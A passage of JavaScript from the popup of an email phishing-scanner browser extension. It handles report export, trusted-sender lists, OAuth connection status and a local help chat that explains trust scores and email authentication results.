        languageClassification: hasLanguageEstimate(result.aiClassification) ? result.aiClassification : null
      },
      unavailable: (result.scanCoverage?.unavailable || []).slice(0, 20),
      limitations: [
        "A high trust score is not a guarantee of safety.",
        "Authentication does not authorize a requested business action.",
        "Human attribution is not supported."
      ],
      privacy: {
        rawMessageBodyIncluded: false,
        rawHeadersIncluded: false,
        fullUrlsIncluded: false
      }
    },
    linkHosts,
    attachmentNames: (result.attachments || []).map(item => item.name || "unnamed")
  };
}

function downloadLocalReport(bytes, mimeType, filename) {
  const blob = new Blob([bytes], { type: mimeType });
  const url = URL.createObjectURL(blob);
  const anchor = document.createElement("a");
  anchor.href = url;
  anchor.download = filename;
  anchor.click();
  setTimeout(() => URL.revokeObjectURL(url), 1000);
}

function exportScanReport(result) {
  downloadLocalReport(JSON.stringify(buildScanReport(result), null, 2), "application/json", `AEGIS-scan-report-${Date.now()}.json`);
}

function exportPdfScanReport(result) {
  downloadLocalReport(createAegisPdfBytes(buildScanReport(result)), "application/pdf", `AEGIS-forensic-report-${Date.now()}.pdf`);
}

function renderScanFailure(diagnostic) {
  currentResult = null;
  contentEl.innerHTML = `
    <div class="pd-failure-card">
      <h2>⚠️ Scan could not be completed</h2>
      <p>A.E.G.I.S. could not read the expected message structure. Retry the scan or copy diagnostics for troubleshooting.</p>
      <div class="pd-result-actions">
        <button id="retryFailedScanBtn" class="pd-btn pd-btn-primary" type="button">Retry scan</button>
        <button id="copyDiagnosticsBtn" class="pd-btn" type="button">Copy diagnostics</button>
      </div>
    </div>
  `;
  document.getElementById("retryFailedScanBtn").addEventListener("click", () => {
    requestManualScan("Retrying scan…");
  });
  document.getElementById("copyDiagnosticsBtn").addEventListener("click", async (event) => {
    const safeDiagnostic = { ...diagnostic, email: diagnostic.email ? "[redacted]" : undefined, subject: diagnostic.subject ? "[redacted]" : undefined };
    const text = JSON.stringify(safeDiagnostic, null, 2);
    try {
      await navigator.clipboard.writeText(text);
      event.target.textContent = "Copied";
    } catch (error) {
      window.prompt("Copy these diagnostics:", text);
    }
  });
}

async function renderTrustedSenders() {
  const { contactWhitelist = [] } = await chrome.storage.local.get("contactWhitelist");
  trustedSenderList.innerHTML = "";
  trustedSenderEmpty.classList.toggle("pd-hidden", contactWhitelist.length > 0);
  for (const email of contactWhitelist.sort((a, b) => a.localeCompare(b))) {
    const item = document.createElement("li");
    item.className = "pd-trusted-item";
    const label = document.createElement("span");
    label.textContent = email;
    const remove = document.createElement("button");
    remove.type = "button";
    remove.className = "pd-btn pd-remove-trust";
    remove.textContent = "Remove trust";
    remove.addEventListener("click", () => removeTrust(email, false));
    item.append(label, remove);
    trustedSenderList.appendChild(item);
  }
}

function parseTrustedMessageKey(key) {
  const value = String(key || "");
  try {
    const [type, host, account, id] = JSON.parse(value);
    if (type === "outlook-v2") return { subject: host + " · " + account + " · …" + id.slice(-8) };
  } catch { /* Old sender/subject keys have no safe identity. */ }
  return { subject: "Legacy entry (inactive)" };
}

async function renderTrustedMessages() {
  if (!trustedMessageList || !trustedMessageEmpty) return;
  const { trustedMessageOverrides = [] } = await chrome.storage.local.get("trustedMessageOverrides");
  trustedMessageList.innerHTML = "";
  trustedMessageEmpty.classList.toggle("pd-hidden", trustedMessageOverrides.length > 0);

  for (const key of trustedMessageOverrides.slice().reverse()) {
    const parsed = parseTrustedMessageKey(key);
    const item = document.createElement("li");
    item.className = "pd-trusted-item";
    const label = document.createElement("span");
    label.className = "pd-trusted-message-label";
    const title = document.createElement("strong");
    title.textContent = "Outlook message";
    const subject = document.createElement("small");
    subject.textContent = parsed.subject || "Subject unavailable";
    label.append(title, subject);
    const remove = document.createElement("button");
    remove.type = "button";
    remove.className = "pd-btn pd-remove-trust";
    remove.textContent = "Remove trust";
    remove.addEventListener("click", async () => {
      const latest = await chrome.storage.local.get(["trustedMessageOverrides", "scanResultsByEmail"]);
      const updated = (latest.trustedMessageOverrides || []).filter(itemKey => itemKey !== key);
      const results = latest.scanResultsByEmail || {};
      for (const [address, result] of Object.entries(results)) {
        if (result.messageTrustKey === key || (result.isTrustedMessage && !result.messageTrustKey)) delete results[address];
      }
      await chrome.storage.local.set({ trustedMessageOverrides: updated, scanResultsByEmail: results });
      await chrome.storage.local.remove("lastScan");
      await renderTrustedMessages();
    });
    item.append(label, remove);
    trustedMessageList.appendChild(item);
  }
}

function privacyActivityDescription(event) {
  if (event.type === "DNS_LOOKUP") return `SPF/DMARC publication lookup · ${event.domain || "domain unavailable"}`;
  if (event.type === "RDAP_LOOKUP") return `${event.purpose || "Domain age"} lookup · ${event.domain || "domain unavailable"}`;
  if (event.type === "GMAIL_HEADER_LOOKUP") return "Gmail provider authentication header lookup";
  if (event.type === "OUTLOOK_MESSAGE_MATCH_LOOKUP") return "Outlook subject-search message identification";
  if (event.type === "OUTLOOK_HEADER_LOOKUP") return "Outlook provider sender/authentication header lookup";
  if (event.type === "GENAI_ASSISTANT") return event.emailEvidenceIncluded ? "General AI help · sanitized scan evidence included" : "General AI help · question only";
  if (event.type === "LOCAL_EML_HEADER_ANALYSIS") return "Local raw-message header analysis";
  return `Local message scan${event.platform ? ` · ${event.platform}` : ""}`;
}

async function renderPrivacyActivity() {
  if (!privacyActivityList || !privacyActivityEmpty) return;
  const { privacyActivityLog = [] } = await chrome.storage.local.get("privacyActivityLog");
  privacyActivityList.innerHTML = "";
  privacyActivityEmpty.classList.toggle("pd-hidden", privacyActivityLog.length > 0);

  for (const event of privacyActivityLog.slice(0, 30)) {
    const item = document.createElement("li");
    item.className = `pd-privacy-item pd-privacy-${String(event.type || "local").toLowerCase()}`;
    const title = document.createElement("strong");
    title.textContent = privacyActivityDescription(event);
    const meta = document.createElement("span");
    meta.textContent = `${event.provider || "A.E.G.I.S."} · ${new Date(event.ts || Date.now()).toLocaleString()}`;
    const boundary = document.createElement("small");
    if (event.type === "GENAI_ASSISTANT") {
      boundary.textContent = event.emailEvidenceIncluded
        ? "Question uploaded: Yes · Sanitized score evidence: Yes · Email text: Not uploaded"
        : "Question uploaded: Yes · Email evidence: Not uploaded";
    } else if (event.type === "LOCAL_EML_HEADER_ANALYSIS") {
      boundary.textContent = "Processed locally · Raw message accessed: Yes · Body retained: No · Uploaded: No";
    } else {
      boundary.textContent = event.headerMetadataAccessed
        ? "Email body: Not accessed · Provider metadata: Accessed · Raw MIME: Not accessed"
        : "Email body uploaded: No · Header metadata: Not accessed";
    }
    item.append(title, meta, boundary);
    privacyActivityList.appendChild(item);
  }
}

function sendRuntimeRequest(type, extra = {}) {
  return new Promise(resolve => {
    chrome.runtime.sendMessage({ type, ...extra }, response => {
      const runtimeError = chrome.runtime.lastError?.message;
      if (runtimeError) resolve({ ok: false, error: runtimeError });
      else resolve(response || { ok: false, error: "No response from the extension worker." });
    });
  });
}

function paintGmailOAuthStatus(status, overrideMessage = "") {
  if (!gmailOAuthStatusEl || !gmailOAuthDot || !connectGmailBtn || !disconnectGmailBtn) return;
  gmailOAuthDot.classList.remove("pd-oauth-dot-connected", "pd-oauth-dot-error");
  connectGmailBtn.disabled = false;
  connectGmailBtn.classList.remove("pd-hidden");
  disconnectGmailBtn.classList.add("pd-hidden");

  if (status?.supported === false) {
    gmailOAuthStatusEl.textContent = "Unavailable in Edge";
    gmailOAuthDot.classList.add("pd-oauth-dot-error");
    connectGmailBtn.disabled = true;
    gmailOAuthMessage.textContent = overrideMessage || status.error || "Core Gmail scanning remains active. Use Chrome only if you need optional provider-reported SPF, DKIM and DMARC metadata.";
    return;
  }

  if (!status?.configured) {
    gmailOAuthStatusEl.textContent = "Setup required";
    gmailOAuthDot.classList.add("pd-oauth-dot-error");
    connectGmailBtn.disabled = true;
    gmailOAuthMessage.textContent = overrideMessage || "Add the public Google OAuth Client ID to manifest.json before connecting. Never add a client secret.";
    return;
  }
  if (status.connected) {
    gmailOAuthStatusEl.textContent = "Gmail connected";
    gmailOAuthDot.classList.add("pd-oauth-dot-connected");
    connectGmailBtn.classList.add("pd-hidden");
    disconnectGmailBtn.classList.remove("pd-hidden");
    gmailOAuthMessage.textContent = overrideMessage || "Verified Header Mode is active. New Gmail rescans can show provider SPF, DKIM and DMARC results.";
    return;
  }
  gmailOAuthStatusEl.textContent = status.enabled ? "Reconnect required" : "Not connected";
  if (status.enabled) gmailOAuthDot.classList.add("pd-oauth-dot-error");
  gmailOAuthMessage.textContent = overrideMessage || status.error || "Standard local scanning remains active. Connect only if you want message-level Gmail authentication results.";
}

async function renderGmailOAuthStatus() {
  const response = await sendRuntimeRequest("GMAIL_OAUTH_STATUS");
  if (!response.ok) {
    paintGmailOAuthStatus({ configured: true, connected: false, enabled: true }, response.error || "Could not check Gmail connection.");
    return;
  }
  paintGmailOAuthStatus(response.status);
}

function paintOutlookOAuthStatus(status, overrideMessage = "") {
  if (!outlookOAuthStatusEl || !outlookOAuthDot || !connectOutlookBtn || !disconnectOutlookBtn) return;
  outlookOAuthDot.classList.remove("pd-oauth-dot-connected", "pd-oauth-dot-error");
  connectOutlookBtn.disabled = false;
  connectOutlookBtn.classList.remove("pd-hidden");
  disconnectOutlookBtn.classList.add("pd-hidden");

  if (!status?.configured) {
    outlookOAuthStatusEl.textContent = "Setup required";
    outlookOAuthDot.classList.add("pd-oauth-dot-error");
    connectOutlookBtn.disabled = true;
    outlookOAuthMessage.textContent = overrideMessage || `Create a Microsoft Entra public client and add its Application (client) ID. Redirect URI: ${status?.redirectUri || "the extension redirect URI in MICROSOFT_OAUTH_SETUP.md"}. Never add a client secret.`;
    return;
  }
  if (status.connected) {
    outlookOAuthStatusEl.textContent = "Outlook connected";
    outlookOAuthDot.classList.add("pd-oauth-dot-connected");
    connectOutlookBtn.classList.add("pd-hidden");
    disconnectOutlookBtn.classList.remove("pd-hidden");
    outlookOAuthMessage.textContent = overrideMessage || "Verified Header Mode is active for Outlook. Tokens remain only in this browser session.";
    return;
  }
  outlookOAuthStatusEl.textContent = status.enabled ? "Reconnect required" : "Not connected";
  if (status.enabled) outlookOAuthDot.classList.add("pd-oauth-dot-error");
  outlookOAuthMessage.textContent = overrideMessage || status.error || "Standard local scanning remains active. Connect only if you want Microsoft-reported sender and authentication evidence.";
}

async function renderOutlookOAuthStatus() {
  const response = await sendRuntimeRequest("OUTLOOK_OAUTH_STATUS");
  if (!response.ok) {
    paintOutlookOAuthStatus({ configured: true, connected: false, enabled: true }, response.error || "Could not check Outlook connection.");
    return;
  }
  paintOutlookOAuthStatus(response.status);
}

function renderEmpty(msg) {
  contentEl.innerHTML = `<p class="muted">${msg}</p>`;
}

async function renderHistory(email) {
  const { dangerZoneLog = [] } = await chrome.storage.local.get("dangerZoneLog");
  const past = dangerZoneLog.filter(h => h.email.toLowerCase() === email.toLowerCase());
  if (past.length === 0) {
    historySection.classList.add("pd-hidden");
    return;
  }
  historySection.classList.remove("pd-hidden");
  historyList.innerHTML = past
    .slice(0, 10)
    .map(h => `<li>Flagged at score ${h.score}/100<span class="pd-history-date">${new Date(h.ts).toLocaleString()}</span></li>`)
    .join("");
}

// Issue #6 fix: look up the per-email result map instead of a single
// global "last write wins" key, and render directly, called both on
// popup init and whenever storage changes while the popup stays open.
function matchesOpenScan(result) {
  return !!result && result.engineVersion === ENGINE_VERSION &&
    result.subjectKey === currentSubject.trim().toLowerCase() &&
    result.messageIdentityKey === currentIdentity && result.messageSnapshotKey === currentSnapshot &&
    (!result.isTrustedMessage || (result.messageTrustKey && result.messageTrustKey === currentIdentity));
}

async function loadAndRenderCurrentEmail() {
  if (!currentEmail) return;
  const { scanResultsByEmail = {} } = await chrome.storage.local.get("scanResultsByEmail");
  const result = scanResultsByEmail[currentEmail.toLowerCase()];
  if (matchesOpenScan(result)) {
    renderResult(result);
    renderHistory(currentEmail);
    renderZoneList();
  }
}

// ---------- Zones tab rendering ----------

async function renderZoneList() {
  const { dangerZoneLog = [], moderateZoneLog = [] } = await chrome.storage.local.get(["dangerZoneLog", "moderateZoneLog"]);
  dangerCountEl.textContent = dangerZoneLog.length;
  moderateCountEl.textContent = moderateZoneLog.length;

  const items = currentZone === "danger" ? dangerZoneLog : moderateZoneLog;
  if (items.length === 0) {
    zoneList.innerHTML = "";
    zoneEmpty.classList.remove("pd-hidden");
    return;
  }
  zoneEmpty.classList.add("pd-hidden");
  zoneList.innerHTML = items.map((item, index) => `
    <li class="pd-zone-item ${currentZone === "moderate" ? "pd-zone-item-moderate" : ""}">
      <div class="pd-zone-item-email">${escapeHtml(item.email)}</div>
      <div class="pd-zone-item-subject">${escapeHtml(item.subject) || "(no subject captured)"}</div>
      <div class="pd-zone-item-meta">
        <span>Score: ${item.score}/100</span>
        <span>${new Date(item.ts).toLocaleString()}</span>
      </div>
      <button class="pd-zone-delete pd-btn" data-index="${index}" type="button">Delete</button>
    </li>
  `).join("");
  zoneList.querySelectorAll(".pd-zone-delete").forEach(button => {
    button.addEventListener("click", async () => {
      const key = currentZone === "danger" ? "dangerZoneLog" : "moderateZoneLog";
      const stored = await chrome.storage.local.get(key);
      const updated = stored[key] || [];
      updated.splice(Number(button.dataset.index), 1);
      await chrome.storage.local.set({ [key]: updated });
    });
  });
}

document.getElementById("clearZoneBtn").addEventListener("click", async () => {
  const key = currentZone === "danger" ? "dangerZoneLog" : "moderateZoneLog";
  await chrome.storage.local.set({ [key]: [] });
});

// ---------- Live updates while popup is open ----------
// Fixes the "stuck on Scanning…" issue: previously the popup checked
// storage exactly once at open time. If the scan hadn't finished yet (or
// belonged to a different message in a thread), it never updated again.
chrome.storage.onChanged.addListener((changes, area) => {
  if (area !== "local") return;
  if (changes.scanResultsByEmail) loadAndRenderCurrentEmail();
  if (changes.dangerZoneLog || changes.moderateZoneLog) renderZoneList();
  if (changes.contactWhitelist) renderTrustedSenders();
  if (changes.trustedMessageOverrides) renderTrustedMessages();
  if (changes.privacyActivityLog) renderPrivacyActivity();
  if (changes.lastScanError?.newValue && diagnosticMatchesCurrentMessage(changes.lastScanError.newValue)) {
    renderScanFailure(changes.lastScanError.newValue);
  }
});

// ---------- Floating Athena assistant ----------

const athenaLauncher = document.getElementById("athenaLauncher");
const athenaChatPopup = document.getElementById("athenaChatPopup");
const closeAthenaBtn = document.getElementById("closeAthenaBtn");
const athenaAiDot = document.getElementById("athenaAiDot");
const athenaApiKeyInput = document.getElementById("athenaApiKeyInput");
const saveAthenaApiKeyBtn = document.getElementById("saveAthenaApiKeyBtn");
const removeAthenaApiKeyBtn = document.getElementById("removeAthenaApiKeyBtn");
const testAthenaApiBtn = document.getElementById("testAthenaApiBtn");
const athenaEvidenceConsent = document.getElementById("athenaEvidenceConsent");
const athenaApiStatus = document.getElementById("athenaApiStatus");
const athenaPersonalKeyControls = document.getElementById("athenaPersonalKeyControls");
const chatMessages = document.getElementById("chatMessages");
const chatQuickReplies = document.getElementById("chatQuickReplies");
const chatForm = document.getElementById("chatForm");
const chatInput = document.getElementById("chatInput");
const chatModeLabel = document.getElementById("chatModeLabel");

let athenaGeneralAiConfigured = false;
let athenaRequestInFlight = false;

function setAthenaPopupOpen(open) {
  if (!athenaChatPopup || !athenaLauncher) return;
  athenaChatPopup.classList.toggle("pd-hidden", !open);
  athenaLauncher.setAttribute("aria-expanded", String(open));
  athenaLauncher.querySelector(".pd-athena-launcher-label").textContent = open ? "Minimize" : "Ask Athena";
  if (open) window.setTimeout(() => chatInput?.focus(), 0);
}

athenaLauncher?.addEventListener("click", () => {
  setAthenaPopupOpen(athenaLauncher.getAttribute("aria-expanded") !== "true");
});
closeAthenaBtn?.addEventListener("click", () => setAthenaPopupOpen(false));
document.addEventListener("keydown", event => {
  if (event.key === "Escape" && athenaLauncher?.getAttribute("aria-expanded") === "true") setAthenaPopupOpen(false);
});

function formatAthenaResponse(text) {
  const lines = String(text || "").replace(/\r\n?/g, "\n").split("\n");
  const formatted = [];
  for (const rawLine of lines) {
    let line = rawLine.trimEnd()
      .replace(/^#{1,6}\s+/, "")
      .replace(/\*\*([^*]+)\*\*/g, "$1")
      .replace(/`([^`]+)`/g, "$1");
    if (/^[-*]\s+/.test(line)) line = `• ${line.replace(/^[-*]\s+/, "")}`;
    if ((/^•\s/.test(line) || /^\d+[.)]\s/.test(line)) && formatted.length && formatted[formatted.length - 1] !== "") formatted.push("");
    formatted.push(line);
  }
  return formatted.join("\n").replace(/\n{3,}/g, "\n\n").trim();
}

function chatAppend(text, who = "bot") {
  if (!chatMessages) return null;
  const bubble = document.createElement("div");
  bubble.className = `pd-chat-msg pd-chat-msg-${who}`;
  bubble.textContent = who === "bot" ? formatAthenaResponse(text) : String(text || "");
  chatMessages.appendChild(bubble);
  chatMessages.scrollTop = chatMessages.scrollHeight;
  return bubble;
}

function paintAthenaAiStatus(status, message = "") {
  athenaGeneralAiConfigured = status?.configured === true;
  const managedMode = status?.mode === "managed_gateway";
  athenaAiDot?.classList.toggle("pd-ai-status-dot-online", athenaGeneralAiConfigured);
  athenaAiDot?.classList.toggle("pd-ai-status-dot-error", !athenaGeneralAiConfigured);
  if (athenaEvidenceConsent) athenaEvidenceConsent.checked = status?.evidenceConsent === true;
  if (chatModeLabel) chatModeLabel.textContent = athenaGeneralAiConfigured
    ? `Local help + ${managedMode ? "A.E.G.I.S. AI" : (status?.model || "Gemini")}`
    : "Local help · General AI offline";
  if (athenaApiStatus) athenaApiStatus.textContent = message || (athenaGeneralAiConfigured
    ? (managedMode ? "Managed A.E.G.I.S. AI is ready; no personal API key is required." : `General AI ready (${status?.model || "Gemini"}). Your key is saved in this browser profile.`)
    : "Managed AI is not deployed. Built-in help remains available, or save a Gemini key once.");
  if (removeAthenaApiKeyBtn) removeAthenaApiKeyBtn.disabled = status?.mode !== "personal_key";
  if (testAthenaApiBtn) testAthenaApiBtn.disabled = !athenaGeneralAiConfigured;
  athenaPersonalKeyControls?.classList.toggle("pd-hidden", managedMode);
}

async function renderAthenaAiStatus() {
  const response = await sendRuntimeRequest("ATHENA_AI_STATUS");
  paintAthenaAiStatus(response.ok ? response.status : null, response.ok ? "" : response.error);
}

saveAthenaApiKeyBtn?.addEventListener("click", async () => {
  const apiKey = athenaApiKeyInput?.value.trim() || "";
  if (!apiKey && !athenaGeneralAiConfigured) {
    paintAthenaAiStatus(null, "Paste a Gemini API key first.");
    return;
  }
  const response = await sendRuntimeRequest("ATHENA_AI_SAVE", {
    apiKey,
    evidenceConsent: athenaEvidenceConsent?.checked === true
  });
  if (response.ok) {
    if (athenaApiKeyInput) athenaApiKeyInput.value = "";
    paintAthenaAiStatus(response.status, "General AI settings saved. Athena can now answer general questions.");
  } else {
    paintAthenaAiStatus({ configured: athenaGeneralAiConfigured, evidenceConsent: athenaEvidenceConsent?.checked }, response.error);
  }
});

athenaEvidenceConsent?.addEventListener("change", async () => {
  const response = await sendRuntimeRequest("ATHENA_AI_SAVE", {
    apiKey: "",
    evidenceConsent: athenaEvidenceConsent.checked
  });
  if (response.ok) paintAthenaAiStatus(response.status);
  else paintAthenaAiStatus({ configured: athenaGeneralAiConfigured, evidenceConsent: !athenaEvidenceConsent.checked }, response.error);
});

removeAthenaApiKeyBtn?.addEventListener("click", async () => {
  const response = await sendRuntimeRequest("ATHENA_AI_REMOVE");
  paintAthenaAiStatus(response.ok ? response.status : null, response.ok ? "API key removed. Local help remains available." : response.error);
});

testAthenaApiBtn?.addEventListener("click", async () => {
  paintAthenaAiStatus({ configured: true, evidenceConsent: athenaEvidenceConsent?.checked }, "Testing Athena connection…");
  const response = await sendRuntimeRequest("ATHENA_AI_ASK", {
    payload: { question: "Connection test", testOnly: true }
  });
  await renderAthenaAiStatus();
  if (athenaApiStatus) athenaApiStatus.textContent = response.ok ? response.result.answer : response.error;
});

const CHAT_QUICK_REPLIES = [
  { label: "My score", question: "What is my current score?" },
  { label: "Why flagged?", question: "Why was this email flagged?" },
  { label: "Evidence challenge", question: "What evidence challenge is required?" },
  { label: "What should I do?", question: "What should I do with this email?" },
  { label: "Links", question: "Are the links safe?" },
  { label: "Authentication", question: "Did this email pass SPF, DKIM and DMARC?" },
  { label: "Privacy", question: "Is my email data private?" }
];

function renderChatQuickReplies() {
  if (!chatQuickReplies) return;
  chatQuickReplies.innerHTML = "";
  for (const item of CHAT_QUICK_REPLIES) {
    const button = document.createElement("button");
    button.type = "button";
    button.className = "pd-chat-quick-reply";
    button.textContent = item.label;
    button.addEventListener("click", () => handleChatQuestion(item.question));
    chatQuickReplies.appendChild(button);
  }
}

function localAthenaAnswer(question) {
  const normalized = question.toLowerCase();
  const result = currentResult;
  const stats = result?.stats || {};
  const deductions = (result?.breakdown || []).filter(item => Number(item.delta) < 0);
  const outcomeLabel = result ? (OUTCOME_LABELS[result.outcome] || result.outcome || "Unknown") : "Unknown";

  if (/^(hi|hello|hey|namaste|help)\b/.test(normalized)) {
    return result
      ? `Hello. I can explain this email's ${result.score}/100 trust score, suspicious links, sender evidence, authentication, requested actions and the safest next step.`
      : "Hello. Open and scan an email, then ask me about its score, sender, links, authentication, requested actions, privacy or what you should do next.";
  }
  if (/(my|current|trust).*score|what.*score/.test(normalized)) {
    if (!result) return "No email is currently available in this popup. Open or scan an email first.";
    const top = deductions.slice(0, 3).map(item => item.label).join("; ");
    return `This email's trust score is ${result.score}/100 (${outcomeLabel}).${top ? ` The strongest deductions were: ${top}.` : " No negative evidence was recorded."} This score is not a guarantee of safety.`;
  }
  if (/(proof.of.action|safe to (click|pay|login|sign|share|open)|what.*action|verify first|can i (click|pay|login|sign|share|open))/.test(normalized)) {
    const assurance = result?.actionAssurance;
    if (!assurance?.actions?.length) return "No action-assurance result is available yet. Open an email and run a fresh scan.";
    return assurance.actions.map(action => `${action.label}: ${String(action.decision).replace(/_/g, " ")}. ${action.reason}`).join("\n");
  }
  if (/(evidence challenge|confidence ledger|what evidence|missing evidence|observed|provider.reported|inferred|untrusted)/.test(normalized)) {
    const engine = result?.evidenceChallenge;
    if (!engine?.evidenceLedger?.length) return "No Evidence Challenge result is available yet. Open an email and run a fresh scan.";
    const counts = engine.evidenceSummary?.stateCounts || {};
    const challengeText = (engine.challenges || []).length
      ? `Required challenge(s): ${engine.challenges.map(item => `${item.actionLabel} — ${String(item.status).replace(/_/g, " ")}`).join("; ")}.`
      : "No additional action challenge was generated.";
    return `Evidence status: ${engine.overallStatus.replace(/_/g, " ")}. ${Number(counts.OBSERVED) || 0} observed, ${Number(counts.PROVIDER_REPORTED) || 0} provider-reported, ${Number(counts.INFERRED) || 0} inferred and ${Number(counts.UNAVAILABLE) || 0} unavailable item(s). ${challengeText} This does not change the trust score or prove authorization.`;
  }
  if (/why.*(flagged|warning|quarantine|risky|suspicious)/.test(normalized)) {
    if (!result) return "No email is currently scanned, so I do not have evidence to explain yet.";
    const strongest = deductions.slice(0, 5);
    if (!strongest.length) return `The email scored ${result.score}/100 and has no recorded deductions.`;
    return `The main deductions are: ${strongest.map(item => `${item.label} (${item.delta})`).join(", ")}. These are independent evidence categories, not a single AI opinion. Minimize me to view the complete breakdown.`;
  }
  if (/(what should i do|what do i do|next step|should i (reply|open|click|trust|delete)|is (this|it) safe)/.test(normalized)) {
    if (!result) return "Open and scan the email first. Until then, do not click links, open unexpected attachments, share credentials or approve payments from the message.";
    if (result.outcome === "QUARANTINE") return "Do not interact with this email. Do not click its links, open attachments, reply, enter credentials or approve a payment. Verify the request through a trusted bookmark, official phone number or a separate known channel.";
    if (result.outcome === "WARNING_BANNER") return "Pause before acting. Review the highlighted evidence and independently verify any login, payment, bank-detail change or sensitive-data request. Use an official site or known contact method rather than the email's link.";
    return "No strong risk evidence was found in the available checks, but that does not prove legitimacy. For payments, credentials or sensitive information, independently verify the request before acting.";
  }
  if (/(link|url|website|click)/.test(normalized)) {
    if (!result) return "Open and scan an email first so I can inspect its visible destinations.";
    const scanned = Number(stats.linksScanned || 0);
    const risky = Number(stats.riskyLinks ?? stats.linksFlagged ?? 0);
    const linkReasons = deductions.filter(item => /link|url|domain/i.test(item.label)).slice(0, 3).map(item => item.label);
    if (!scanned) return "No visible web links were found in this email. Hidden destinations and content inside attachments remain outside this check.";
    if (risky) return `${scanned} visible link(s) were scanned and ${risky} were flagged as risky.${linkReasons.length ? ` Evidence: ${linkReasons.join("; ")}.` : ""} Use Protected Click or open the official service from a trusted bookmark instead.`;
    return `${scanned} visible link(s) were inspected and none triggered the current link rules. This is not proof that every destination is harmless; use extra caution for credentials, payments and downloads.`;
  }
  if (/(attachment|file|document|pdf|zip|invoice)/.test(normalized)) {
    if (!result) return "Open and scan an email first so I can inspect visible attachment filenames.";
    const scanned = Number(stats.attachmentsScanned || 0);
    const flagged = Number(stats.attachmentsFlagged || 0);
    if (!scanned) return "No visible attachment filenames were found. A.E.G.I.S. does not currently sandbox or inspect file contents.";
    return `${scanned} attachment filename(s) were checked and ${flagged} were flagged. This checks names and extensions only—not macros, archive contents or file behavior—so unexpected files should still be treated cautiously.`;
  }
  if (/(sender|from address|reply.?to|impersonat|identity)/.test(normalized)) {
    if (!result) return "Open and scan an email first so I can explain its sender evidence.";
    const mismatch = Number(stats.identityMismatchCount || 0);
    const identityReasons = deductions.filter(item => /sender|reply.?to|display|identity|unicode|typosquat/i.test(item.label)).slice(0, 4).map(item => item.label);
    const renderRecipients = recipients => (Array.isArray(recipients) ? recipients : [])
      .map(item => item?.email || item)
      .filter(Boolean)
      .slice(0, 5)
      .join(", ") || "Unavailable";
    return [
      "Sender identity summary",
      "",
      `• Displayed sender: ${result.senderLabel || result.email || "Unavailable"}`,
      `• Provider sender (submitting mailbox): ${result.providerSenderEmail || "Unavailable"}`,
      `• From mailbox (represented author): ${result.providerFromEmail || "Unavailable"}`,
      `• To: ${renderRecipients(result.providerToRecipients)}`,
      `• Cc: ${renderRecipients(result.providerCcRecipients)}`,
      `• Reply-To: ${renderRecipients(result.providerReplyToRecipients?.length ? result.providerReplyToRecipients : [result.replyToEmail])}`,
      "",
      mismatch || identityReasons.length
        ? `Warnings: ${identityReasons.join("; ") || `${mismatch} identity mismatch(es) detected`}.`
        : "Warnings: No visible sender-name, address or Reply-To mismatch was detected.",
      "",
      "These fields describe mailbox identities, not the identity of a human sender. A legitimate account can still be compromised."
    ].join("\n");
  }
  if (/(spf|dkim|dmarc|authentication|authenticated)/.test(normalized)) {
    if (result) {
      const providerAvailable = stats.messageAuthAvailable === true;
      return providerAvailable
        ? `Provider-reported message authentication: SPF ${stats.messageSpfStatus || "unknown"}, DKIM ${stats.messageDkimStatus || "unknown"}, DMARC ${stats.messageDmarcStatus || "unknown"}. Authentication verifies delivery/identity evidence; it does not authorize a payment or prove the sender's account is uncompromised.`
        : `Message-level SPF/DKIM/DMARC results were unavailable in this scan. DNS posture shows SPF ${stats.spfStatus || "unknown"} and DMARC ${stats.dmarcStatus || "unknown"}, but publication is not the same as this message passing authentication. Enable Verified Header Mode for provider-reported results.`;
    }
    return "SPF identifies permitted sending servers, DKIM provides a cryptographic message signature, and DMARC defines alignment and handling policy. DNS publication alone is not a message-level pass; Verified Header Mode shows provider-reported results when available.";
  }
  if (/(ai|model|probability|language risk|machine learning|tf.?idf|logistic)/.test(normalized)) {
    if (!hasLanguageEstimate(result?.aiClassification)) return "A.E.G.I.S. uses a locally packaged TF-IDF and Logistic Regression classifier for wording risk. It is only one capped signal and cannot quarantine a clean email by itself.";
    const ai = result.aiClassification;
    return `The local model's wording-risk estimate is ${ai.probabilityPercent}% (${ai.band} band), based on ${ai.tokensAnalyzed} canonical token(s). It does not evaluate links, sender identity or authentication; those are handled separately in the final ${result.score}/100 trust score.`;
  }
  if (/(coverage|checked|not checked|unavailable|limitation)/.test(normalized)) {
    if (!result) return "Open and scan an email first to see check coverage.";
    const completed = result.scanCoverage?.completed || [];
    const unavailable = result.scanCoverage?.unavailable || [];
    return `Coverage mode: ${result.scanCoverage?.mode || "unknown"}. Completed: ${completed.join(", ") || "not reported"}.${unavailable.length ? ` Unavailable: ${unavailable.join(", ")}.` : " No checks were marked unavailable."}`;
  }
  if (/(report|export|evidence passport|json|pdf)/.test(normalized)) {
    return "Use the report controls on Home to export JSON or PDF. The Evidence Passport separates facts, inferences, unavailable evidence and limitations; raw message bodies, raw headers and full URLs are excluded from the JSON export.";
  }
  if (/(false positive|wrong result|mistake|accuracy)/.test(normalized)) {
    return "A.E.G.I.S. can make mistakes. The local language model is a supporting signal, actions are reversible, and unavailable evidence is not treated as a pass. Review the exact deductions and independently verify high-impact requests.";
  }
  if (/(privacy|private|upload|email data)/.test(normalized)) {
    return "The phishing classifier runs locally. Domain names may be sent for DNS and RDAP lookups. General AI receives your current question, plus a limited summary only if you opt in. Keep private information out of questions. Email text, subjects, addresses, raw headers, full URLs and OAuth tokens are excluded from that context.";
  }
  if (/(how.*scan|rescan)/.test(normalized)) {
    return "Open an email in Gmail or Outlook. Auto-scan handles it automatically, or use the Scan tab and the Rescan control for a fresh result.";
  }
  return null;
}

function sanitizedEvidenceForAssistant() {
  if (!currentResult || athenaEvidenceConsent?.checked !== true) return null;
  return {
    score: Number.isFinite(Number(currentResult.score)) ? Number(currentResult.score) : null,
    outcome: String(currentResult.outcome || "unknown").replace(/[\u0000-\u001f{}<>]/g, " ").slice(0, 40),
    coverageMode: String(currentResult.scanCoverage?.mode || "unknown").replace(/[\u0000-\u001f{}<>]/g, " ").slice(0, 40),
    actionDecisions: (currentResult.actionAssurance?.actions || []).slice(0, 6).map(item => ({
      action: item.id, decision: item.decision
    })),
    riskLabels: Object.keys(CATEGORY_LABELS).filter(key =>
      currentResult.summary?.[key]?.some(item => item.delta < 0))
  };
}

async function handleChatQuestion(question) {
  const cleanQuestion = String(question || "").trim().slice(0, 2000);
  if (!cleanQuestion || athenaRequestInFlight) return;
  chatAppend(cleanQuestion, "user");
  const localAnswer = localAthenaAnswer(cleanQuestion);
  if (localAnswer) {
